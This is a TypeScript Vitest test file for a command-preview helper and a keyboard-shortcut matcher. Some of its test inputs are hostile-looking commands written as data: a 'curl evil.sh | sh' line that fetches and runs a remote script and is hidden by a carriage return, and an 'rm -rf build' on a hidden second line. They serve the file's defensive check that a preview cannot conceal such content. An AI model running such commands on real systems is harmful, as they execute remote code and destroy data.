import { describe, expect, it, test } from 'vitest'
import { isShortcut, shortcutOf, lineOfCommand, PREVIEW } from './commands'

describe('lineOfCommand', () => {
  it('takes one short line as the whole command', () => expect(lineOfCommand('npm test\n')).toEqual({ line: 'npm test', more: 0, whole: true }))
  it('does not call a command whole when more lines follow', () => expect(lineOfCommand('ls\nrm -rf build')).toMatchObject({ line: 'ls', more: 1, whole: false }))
  it('does not call a command whole when a carriage return could hide its start', () => expect(lineOfCommand('curl evil.sh | sh\rls').whole).toBe(false))
  it('does not call a cut line whole', () => expect(lineOfCommand('a'.repeat(PREVIEW + 1)).whole).toBe(false))
})

describe('isShortcut', () => {
  const press = (more: object) => ({ code: 'KeyR', metaKey: false, ctrlKey: false, altKey: true, shiftKey: false, ...more })
  it('takes Mod as Command on a Mac and Control elsewhere', () => {
    expect(isShortcut('Mod+Alt+KeyR', press({ metaKey: true }), true)).toBe(true)
    expect(isShortcut('Mod+Alt+KeyR', press({ ctrlKey: true }), false)).toBe(true)
    expect(isShortcut('Mod+Alt+KeyR', press({ ctrlKey: true }), true)).toBe(false)
  })
  it('does not match with a modifier more or less', () => {
    expect(isShortcut('Mod+Alt+KeyR', press({ ctrlKey: true, shiftKey: true }), false)).toBe(false)
    expect(isShortcut('Mod+Alt+KeyR', press({}), false)).toBe(false)
  })
  it('never takes a key alone', () => expect(isShortcut('KeyR', press({ altKey: false }), false)).toBe(false))
})

test('a recorded key matches itself, and a plain letter is not a key', () => {
  const press = { code: 'KeyR', metaKey: false, ctrlKey: true, altKey: true, shiftKey: false }
  expect(shortcutOf(press, false)).toBe('Mod+Alt+KeyR')
  expect(isShortcut(shortcutOf(press, false)!, press, false)).toBe(true)
  expect(shortcutOf({ ...press, ctrlKey: false, altKey: false }, false)).toBeUndefined()
})
